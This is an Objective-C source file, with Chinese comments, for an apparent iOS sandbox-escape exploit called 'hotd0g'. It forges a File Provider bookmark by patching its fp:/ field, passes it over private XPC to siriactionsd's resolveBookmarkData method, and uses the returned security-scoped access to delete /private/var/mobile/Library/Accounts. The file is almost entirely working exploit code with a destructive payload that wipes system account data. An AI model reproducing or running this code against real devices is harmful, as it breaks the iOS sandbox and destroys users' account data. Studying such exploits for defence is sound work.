#import "HotdogCore.h"
#import "FPSandboxingURLWrapper.h"
#import <objc/message.h>

// iOS SDK 不公开的 macOS 常量/接口，按私有声明使用（运行时存在）
#define HotdogURLBookmarkCreationWithSecurityScope ((NSURLBookmarkCreationOptions)0x800)

@interface NSXPCConnection (HotdogPrivate)
+ (NSXPCConnection *)hotdog_connectionWithMachServiceName:(NSString *)name options:(NSXPCConnectionOptions)options;
@end

@implementation NSXPCConnection (HotdogPrivate)
+ (NSXPCConnection *)hotdog_connectionWithMachServiceName:(NSString *)name options:(NSXPCConnectionOptions)options {
    // initWithMachServiceName:options: 在 iOS SDK 标记 API_UNAVAILABLE，但运行时存在，用 objc_msgSend 直接调用
    NSXPCConnection *conn = [NSXPCConnection alloc];
    typedef id (*InitFn)(id, SEL, NSString *, NSXPCConnectionOptions);
    InitFn fn = (InitFn)objc_msgSend;
    return fn(conn, sel_registerName("initWithMachServiceName:options:"), name, options);
}
@end

static NSString * const kSiriactionsService   = @"com.apple.siri.VoiceShortcuts.xpc";
static NSString * const kLocalStorageProvider = @"com.apple.LocalStorage.FileProvider";
static NSString * const kTargetPath           = @"/private/var/mobile/Library/Accounts";

static NSString * const kBlobKey      = @"hotdog.fpBlob";
static NSString * const kDomainKey    = @"hotdog.fpDomain";
static NSString * const kProviderKey  = @"hotdog.fpProvider";
static NSString * const kBookmarkFile = @"hotdog-bookmark.bin";

// 与 siriactionsd 暴露的 VCVoiceShortcutManagerXPCInterface 对齐（漏洞方法本身）
@protocol VCVoiceShortcutManagerXPCInterface <NSObject>
- (void)resolveBookmarkData:(NSData *)bookmarkData
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
@end

// fsgetpath 候选签名（结果类型 × 回调命名两个维度，共 4 个变体）
@protocol HotdogLSNum <NSObject>
- (void)fsgetpath:(NSString *)path completionHandler:(void (^)(NSNumber *inode, NSError *error))completionHandler;
- (void)fsgetpath:(NSString *)path completion:(void (^)(NSNumber *inode, NSError *error))completion;
@end

@protocol HotdogLSStr <NSObject>
- (void)fsgetpath:(NSString *)path completionHandler:(void (^)(NSString *result, NSError *error))completionHandler;
- (void)fsgetpath:(NSString *)path completion:(void (^)(NSString *result, NSError *error))completion;
@end

static uint32_t HotdogBE32(const uint8_t *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

@implementation HotdogCore {
    dispatch_queue_t _q;
}

+ (instancetype)shared {
    static HotdogCore *instance = nil;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        instance = [[HotdogCore alloc] init];
    });
    return instance;
}

- (instancetype)init {
    if ((self = [super init])) {
        _q = dispatch_queue_create("com.hotdog.core", DISPATCH_QUEUE_SERIAL);
    }
    return self;
}

#pragma mark - 日志

- (void)log:(NSString *)line {
    NSString *msg = [NSString stringWithFormat:@"[%@] %@",
                     [NSDateFormatter localizedStringFromDate:[NSDate date]
                                                    dateStyle:NSDateFormatterNoStyle
                                                    timeStyle:NSDateFormatterMediumStyle], line];
    NSLog(@"[hotdog] %@", line);
    dispatch_async(dispatch_get_main_queue(), ^{
        if (self.logSink) self.logSink(msg);
    });
}

- (void)finish:(void (^)(BOOL, NSString *))completion ok:(BOOL)ok msg:(NSString *)msg {
    [self log:msg];
    dispatch_async(dispatch_get_main_queue(), ^{
        if (completion) completion(ok, msg);
    });
}

- (NSError *)err:(NSString *)msg {
    return [NSError errorWithDomain:@"hotdog" code:2
                           userInfo:@{NSLocalizedDescriptionKey: msg}];
}

#pragma mark - 种子书签

- (BOOL)hasSeededBlob {
    return [[NSUserDefaults standardUserDefaults] stringForKey:kBlobKey].length > 0;
}

- (NSString *)bookmarkFilePath {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    return [docs stringByAppendingPathComponent:kBookmarkFile];
}

- (NSDictionary *)parseFpFromBookmark:(NSData *)bm {
    NSData *needle = [@"fp:/" dataUsingEncoding:NSASCIIStringEncoding];
    NSRange r = [bm rangeOfData:needle options:0 range:NSMakeRange(0, bm.length)];
    if (r.location == NSNotFound) return nil;

    const uint8_t *b = bm.bytes;
    NSUInteger i = r.location;
    while (i < bm.length) {
        uint8_t c = b[i];
        if (c == 0 || c < 0x20 || c > 0x7e) break;
        i++;
    }
    NSString *fp = [[NSString alloc] initWithBytes:b + r.location
                                            length:(i - r.location)
                                          encoding:NSASCIIStringEncoding];
    // fp:/<blob>/<provider>/<domain>/<item>
    NSArray *parts = [fp componentsSeparatedByString:@"/"];
    if (parts.count < 5) return nil;
    NSString *item = [[parts subarrayWithRange:NSMakeRange(4, parts.count - 4)] componentsJoinedByString:@"/"];
    return @{ @"blob": parts[1], @"provider": parts[2], @"domain": parts[3], @"item": item, @"fp": fp };
}

- (void)seedBlobWithURL:(NSURL *)url completion:(void (^)(BOOL, NSString *))completion {
    dispatch_async(_q, ^{
        [self log:[@"seed: " stringByAppendingString:url.absoluteString]];
        [url startAccessingSecurityScopedResource];
        NSError *err = nil;
        NSData *bm = [url bookmarkDataWithOptions:HotdogURLBookmarkCreationWithSecurityScope
                   includingResourceValuesForKeys:nil
                                    relativeToURL:nil
                                            error:&err];
        [url stopAccessingSecurityScopedResource];
        if (!bm) {
            [self finish:completion ok:NO msg:[@"书签创建失败: " stringByAppendingString:(err.localizedDescription ?: @"?")]];
            return;
        }
        NSDictionary *parsed = [self parseFpFromBookmark:bm];
        if (!parsed) {
            [self finish:completion ok:NO msg:@"书签中没有 fp:/ 标识：请选择存放在 iCloud Drive 或“我的 iPhone”里的文件"];
            return;
        }
        [self log:[@"fp: " stringByAppendingString:parsed[@"fp"]]];
        [self log:[@"  blob     = " stringByAppendingString:parsed[@"blob"]]];
        [self log:[@"  provider = " stringByAppendingString:parsed[@"provider"]]];
        [self log:[@"  domain   = " stringByAppendingString:parsed[@"domain"]]];
        [self log:[@"  item     = " stringByAppendingString:parsed[@"item"]]];

        NSUserDefaults *ud = [NSUserDefaults standardUserDefaults];
        [ud setObject:parsed[@"blob"] forKey:kBlobKey];
        [ud setObject:parsed[@"domain"] forKey:kDomainKey];
        [ud setObject:parsed[@"provider"] forKey:kProviderKey];
        [ud synchronize];
        [bm writeToFile:[self bookmarkFilePath] atomically:YES];

        [self finish:completion ok:YES msg:[NSString stringWithFormat:@"种子已就绪 (provider=%@)", parsed[@"provider"]]];
    });
}

#pragma mark - 书签改写：保留 blob，替换 provider/domain/item

- (NSData *)forgeBookmark:(NSData *)bm withURLString:(NSString *)newURL error:(NSError **)outErr {
    NSMutableData *work = [bm mutableCopy];
    NSData *needle = [@"fp:/" dataUsingEncoding:NSASCIIStringEncoding];
    int hits = 0;

    while (1) {
        NSRange r = [work rangeOfData:needle options:0 range:NSMakeRange(0, work.length)];
        if (r.location == NSNotFound) break;
        if (r.location < 4) { if (outErr) *outErr = [self err:@"fp 标记位置异常"]; return nil; }

        const uint8_t *b = work.bytes;

        // 反向扫描找长度前缀：len @off 满足 off+4+len == fp 字符串起点
        NSUInteger lenOff = NSNotFound;
        uint32_t oldLen = 0;
        for (NSUInteger off = r.location - 4; ; off--) {
            uint32_t L = HotdogBE32(b + off);
            if (off + 4 + L == r.location) { lenOff = off; oldLen = L; break; }
            if (off == 0) break;
        }
        if (lenOff == NSNotFound) { if (outErr) *outErr = [self err:@"未找到 fp 字符串的长度前缀"]; return nil; }

        NSUInteger dataStart = r.location;
        NSUInteger strEnd = dataStart;
        while (strEnd < dataStart + oldLen) {
            uint8_t c = b[strEnd];
            if (c == 0 || c < 0x20 || c > 0x7e) break;
            strEnd++;
        }
        BOOL hadNul = NO;
        for (NSUInteger k = strEnd; k < dataStart + oldLen; k++) {
            if (b[k] != 0) { if (outErr) *outErr = [self err:@"URL 字段含非零尾随数据，改写中止"]; return nil; }
            hadNul = YES;
        }

        uint32_t oldPad = (uint32_t)((4 - ((8 + oldLen) % 4)) % 4);
        NSUInteger fieldEnd = dataStart + oldLen + oldPad;
        uint32_t fieldType = (lenOff >= 4) ? HotdogBE32(b + lenOff - 4) : 0;
        [self log:[NSString stringWithFormat:@"patch: 字段 type=0x%08x oldLen=%u @%lu",
                   fieldType, oldLen, (unsigned long)lenOff]];

        NSData *newStr = [newURL dataUsingEncoding:NSASCIIStringEncoding];
        uint32_t newLen = (uint32_t)(newStr.length + (hadNul ? 1 : 0));
        uint32_t newPad = (uint32_t)((4 - ((8 + newLen) % 4)) % 4);
        int64_t delta = (int64_t)(4 + newLen + newPad) - (int64_t)(4 + oldLen + oldPad);

        // 若该字段嵌套在更外层字段里（len 前缀再往前 8 字节），同步修正外层长度
        NSUInteger outerLenOff = NSNotFound;
        uint32_t outerNewLen = 0;
        if (lenOff >= 8) {
            uint32_t L2 = HotdogBE32(b + lenOff - 8);
            NSUInteger outerDataStart = lenOff - 4;
            if (outerDataStart + L2 >= fieldEnd && outerDataStart + L2 <= work.length) {
                outerLenOff = lenOff - 8;
                outerNewLen = (uint32_t)((int64_t)L2 + delta);
            }
        }

        NSMutableData *out = [NSMutableData data];
        [out appendData:[work subdataWithRange:NSMakeRange(0, lenOff)]];
        uint8_t lb[4] = { (uint8_t)(newLen >> 24), (uint8_t)(newLen >> 16),
                          (uint8_t)(newLen >> 8), (uint8_t)newLen };
        [out appendBytes:lb length:4];
        [out appendData:newStr];
        if (hadNul) { [out appendBytes:"\0" length:1]; }
        for (uint32_t k = 0; k < newPad; k++) { [out appendBytes:"\0" length:1]; }
        if (fieldEnd < work.length) {
            [out appendData:[work subdataWithRange:NSMakeRange(fieldEnd, work.length - fieldEnd)]];
        }
        if (outerLenOff != NSNotFound) {
            uint8_t ob[4] = { (uint8_t)(outerNewLen >> 24), (uint8_t)(outerNewLen >> 16),
                              (uint8_t)(outerNewLen >> 8), (uint8_t)outerNewLen };
            [out replaceBytesInRange:NSMakeRange(outerLenOff, 4) withBytes:ob];
            [self log:[NSString stringWithFormat:@"patch: 同步修正外层长度 %u → %u", HotdogBE32(b + outerLenOff), outerNewLen]];
        }
        work = out;
        hits++;
    }

    if (hits == 0) { if (outErr) *outErr = [self err:@"书签中没有 fp:/ 字段"]; return nil; }
    [self log:[NSString stringWithFormat:@"patch: 共替换 %d 处 fp 标识", hits]];
    return work;
}

#pragma mark - siriactionsd XPC（漏洞点）

- (void)resolveViaSiriactions:(NSData *)bm completion:(void (^)(FPSandboxingURLWrapper *, NSError *))completion {
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block FPSandboxingURLWrapper *result = nil;
    __block NSError *resultErr = nil;
    __block BOOL done = NO;

    NSXPCConnection *conn = [NSXPCConnection hotdog_connectionWithMachServiceName:kSiriactionsService options:0];
    NSXPCInterface *ifc = [NSXPCInterface interfaceWithProtocol:@protocol(VCVoiceShortcutManagerXPCInterface)];
    NSSet *allowed = [NSSet setWithObjects:[FPSandboxingURLWrapper class], [NSURL class], [NSData class],
                      [NSString class], [NSNumber class], [NSArray class], [NSDictionary class], [NSError class], nil];
    SEL sel = @selector(resolveBookmarkData:completion:);
    [ifc setClasses:allowed forSelector:sel argumentIndex:0 ofReply:NO];
    [ifc setClasses:allowed forSelector:sel argumentIndex:0 ofReply:YES];
    conn.remoteObjectInterface = ifc;
    [conn resume];
    [self log:[@"已连接 " stringByAppendingString:kSiriactionsService]];

    id<VCVoiceShortcutManagerXPCInterface> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        [self log:[@"XPC error: " stringByAppendingString:(e.localizedDescription ?: @"?")]];
        if (!done) {
            done = YES;
            resultErr = e;
            dispatch_semaphore_signal(sem);
        }
    }];

    @try {
        [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *wrapper, NSError *e) {
            if (done) return;
            done = YES;
            result = wrapper;
            resultErr = e;
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) {
        [self log:[@"resolve 调用异常: " stringByAppendingString:(ex.reason ?: @"?")]];
        if (!done) {
            done = YES;
            resultErr = [self err:[@"调用异常: " stringByAppendingString:(ex.reason ?: @"")]];
            dispatch_semaphore_signal(sem);
        }
    }

    (void)dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 30 * NSEC_PER_SEC));
    if (!done) {
        resultErr = [self err:@"siriactionsd 响应超时"];
    }
    [conn invalidate];
    completion(result, resultErr);
}

#pragma mark - fsgetpath（LocalStorage FileProvider 的 inode 查询）

- (void)fsgetpathFor:(NSString *)path completion:(void (^)(NSString *inode, NSString *detail))completion {
    NSArray *services = @[ @"com.apple.FileProvider.LocalStorage",
                           @"com.apple.LocalStorage.FileProvider",
                           @"com.apple.FileProvider" ];
    [self attemptFsgetpathServiceList:services index:0 variant:0 path:path completion:completion];
}

- (void)attemptFsgetpathServiceList:(NSArray *)services index:(NSUInteger)si variant:(NSUInteger)vi
                               path:(NSString *)path completion:(void (^)(NSString *, NSString *))completion {
    if (si >= services.count) {
        completion(nil, @"所有 fsgetpath 尝试均失败（可改用手动 inode）");
        return;
    }
    [self attemptFsgetpathService:services[si] variant:vi path:path
                       completion:^(BOOL ok, id result, NSString *detail) {
        if (ok) {
            NSString *inode = nil;
            if ([result isKindOfClass:NSNumber.class]) {
                inode = [(NSNumber *)result stringValue];
            } else if ([result isKindOfClass:NSString.class]) {
                NSString *s = (NSString *)result;
                if (s.length > 0 &&
                    [s stringByTrimmingCharactersInSet:[NSCharacterSet decimalDigitCharacterSet]].length == 0) {
                    inode = s;
                }
            }
            if (inode.length > 0) { completion(inode, nil); return; }
            [self log:[@"  ✗ 结果无法解析为 inode: " stringByAppendingString:[result description]]];
            [self attemptFsgetpathServiceList:services index:si + 1 variant:0 path:path completion:completion];
        } else {
            [self log:[@"  ✗ " stringByAppendingString:detail]];
            if (vi < 3) {
                [self attemptFsgetpathServiceList:services index:si variant:vi + 1 path:path completion:completion];
            } else {
                [self attemptFsgetpathServiceList:services index:si + 1 variant:0 path:path completion:completion];
            }
        }
    }];
}

- (void)attemptFsgetpathService:(NSString *)svc variant:(NSUInteger)vi path:(NSString *)path
                     completion:(void (^)(BOOL ok, id result, NSString *detail))completion {
    BOOL numbers = (vi % 2 == 0);
    BOOL reply   = (vi >= 2);
    [self log:[NSString stringWithFormat:@"fsgetpath 尝试: %@ 结果=%@ 方法=%@",
               svc, numbers ? @"NSNumber" : @"NSString", reply ? @"completion:" : @"completionHandler:"]];

    NSXPCConnection *conn = [NSXPCConnection hotdog_connectionWithMachServiceName:svc options:0];
    NSXPCInterface *ifc = numbers ? [NSXPCInterface interfaceWithProtocol:@protocol(HotdogLSNum)]
                                  : [NSXPCInterface interfaceWithProtocol:@protocol(HotdogLSStr)];
    NSSet *cls = [NSSet setWithObjects:[NSNumber class], [NSString class], [NSError class], nil];
    SEL s1 = @selector(fsgetpath:completionHandler:);
    SEL s2 = @selector(fsgetpath:completion:);
    [ifc setClasses:cls forSelector:s1 argumentIndex:0 ofReply:NO];
    [ifc setClasses:cls forSelector:s2 argumentIndex:0 ofReply:NO];
    [ifc setClasses:cls forSelector:s1 argumentIndex:0 ofReply:YES];
    [ifc setClasses:cls forSelector:s2 argumentIndex:0 ofReply:YES];
    conn.remoteObjectInterface = ifc;
    [conn resume];

    __block BOOL done = NO;
    void (^finish)(BOOL, id, NSString *) = ^(BOOL ok, id res, NSString *detail) {
        if (done) return;
        done = YES;
        [conn invalidate];
        completion(ok, res, detail);
    };

    @try {
        if (numbers) {
            id<HotdogLSNum> p = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
                finish(NO, nil, e.localizedDescription ?: @"xpc error");
            }];
            if (reply) {
                [p fsgetpath:path completion:^(NSNumber *ino, NSError *e) {
                    if (ino) finish(YES, ino, nil);
                    else finish(NO, nil, e.localizedDescription ?: @"空结果");
                }];
            } else {
                [p fsgetpath:path completionHandler:^(NSNumber *ino, NSError *e) {
                    if (ino) finish(YES, ino, nil);
                    else finish(NO, nil, e.localizedDescription ?: @"空结果");
                }];
            }
        } else {
            id<HotdogLSStr> p = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
                finish(NO, nil, e.localizedDescription ?: @"xpc error");
            }];
            if (reply) {
                [p fsgetpath:path completion:^(NSString *res, NSError *e) {
                    if (res) finish(YES, res, nil);
                    else finish(NO, nil, e.localizedDescription ?: @"空结果");
                }];
            } else {
                [p fsgetpath:path completionHandler:^(NSString *res, NSError *e) {
                    if (res) finish(YES, res, nil);
                    else finish(NO, nil, e.localizedDescription ?: @"空结果");
                }];
            }
        }
    } @catch (NSException *ex) {
        finish(NO, nil, [@"异常: " stringByAppendingString:(ex.reason ?: @"?")]);
    }

    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5.0 * NSEC_PER_SEC)),
                   dispatch_get_global_queue(0, 0), ^{
        finish(NO, nil, @"超时");
    });
}

#pragma mark - 主流程

- (void)runDeleteWithManualInode:(NSString *)manualInode completion:(void (^)(BOOL, NSString *))completion {
    dispatch_async(_q, ^{
        [self log:@"================ hotd0g ================"];
        [self log:[@"目标: " stringByAppendingString:kTargetPath]];

        NSUserDefaults *ud = [NSUserDefaults standardUserDefaults];
        NSString *blob = [ud stringForKey:kBlobKey];
        NSString *domain = [ud stringForKey:kDomainKey] ?: @"";
        NSData *bm = [NSData dataWithContentsOfFile:[self bookmarkFilePath]];
        if (!blob.length || !bm) {
            [self finish:completion ok:NO msg:@"缺少种子书签：请先点 Seed blob 并选择 iCloud/“我的 iPhone” 中的文件"];
            return;
        }

        NSString *inode = [manualInode stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
        if (!inode.length) {
            [self log:@"自动查询 inode (fsgetpath)…"];
            __block NSString *found = nil;
            __block NSString *detail = nil;
            dispatch_semaphore_t sem = dispatch_semaphore_create(0);
            [self fsgetpathFor:kTargetPath completion:^(NSString *ino, NSString *d) {
                found = ino;
                detail = d;
                dispatch_semaphore_signal(sem);
            }];
            (void)dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 90 * NSEC_PER_SEC));
            if (!found) {
                [self finish:completion ok:NO msg:[@"自动获取 inode 失败: " stringByAppendingString:(detail ?: @"超时")]];
                return;
            }
            inode = found;
        }
        [self log:[@"inode = " stringByAppendingString:inode]];

        // fp:/<blob>/<provider>/<domain>/<item> —— blob 保留真实值，provider/item 换成 LocalStorage + fid=<inode>
        NSString *fp = [NSString stringWithFormat:@"fp:/%@/%@/%@/fid=%@", blob, kLocalStorageProvider, domain, inode];
        [self log:[@"伪造 fp 标识: " stringByAppendingString:fp]];

        NSError *perr = nil;
        NSData *patched = [self forgeBookmark:bm withURLString:fp error:&perr];
        if (!patched) {
            [self finish:completion ok:NO msg:[@"书签改写失败: " stringByAppendingString:perr.localizedDescription]];
            return;
        }
        [self log:[NSString stringWithFormat:@"改写后书签 %lu 字节", (unsigned long)patched.length]];

        [self resolveViaSiriactions:patched completion:^(FPSandboxingURLWrapper *wrapper, NSError *xerr) {
            if (!wrapper) {
                [self finish:completion ok:NO msg:[@"siriactionsd 解析失败: " stringByAppendingString:(xerr.localizedDescription ?: @"未知")]];
                return;
            }
            NSURL *u = wrapper.url;
            BOOL consumed = [wrapper startAccessingSecurityScopedResource];
            [self log:[NSString stringWithFormat:@"wrapper url=%@ 扩展消费=%d", u, consumed]];
            if (u) [u startAccessingSecurityScopedResource];

            NSFileManager *fm = [NSFileManager defaultManager];
            BOOL exists = [fm fileExistsAtPath:kTargetPath];
            [self log:[NSString stringWithFormat:@"目标存在: %d", exists]];

            NSError *derr = nil;
            BOOL ok = NO;
            if (exists) {
                ok = [fm removeItemAtPath:kTargetPath error:&derr];
                if (!ok) {
                    [self log:[@"直接删除失败，清空内容后再删: " stringByAppendingString:(derr.localizedDescription ?: @"?")]];
                    NSArray *sub = [fm contentsOfDirectoryAtPath:kTargetPath error:nil];
                    for (NSString *s in sub) {
                        [fm removeItemAtPath:[kTargetPath stringByAppendingPathComponent:s] error:nil];
                    }
                    derr = nil;
                    ok = [fm removeItemAtPath:kTargetPath error:&derr];
                }
            }

            BOOL gone = ![fm fileExistsAtPath:kTargetPath];
            if (gone) {
                [self log:@"✅ 删除成功"];
                [self finish:completion ok:YES msg:@"✅ /var/mobile/Library/Accounts 已删除（accountsd 在需要时可能重建）"];
            } else {
                [self finish:completion ok:NO msg:[@"❌ 删除失败: " stringByAppendingString:(derr ? derr.localizedDescription : @"仍然存在")]];
            }
        }];
    });
}

@end
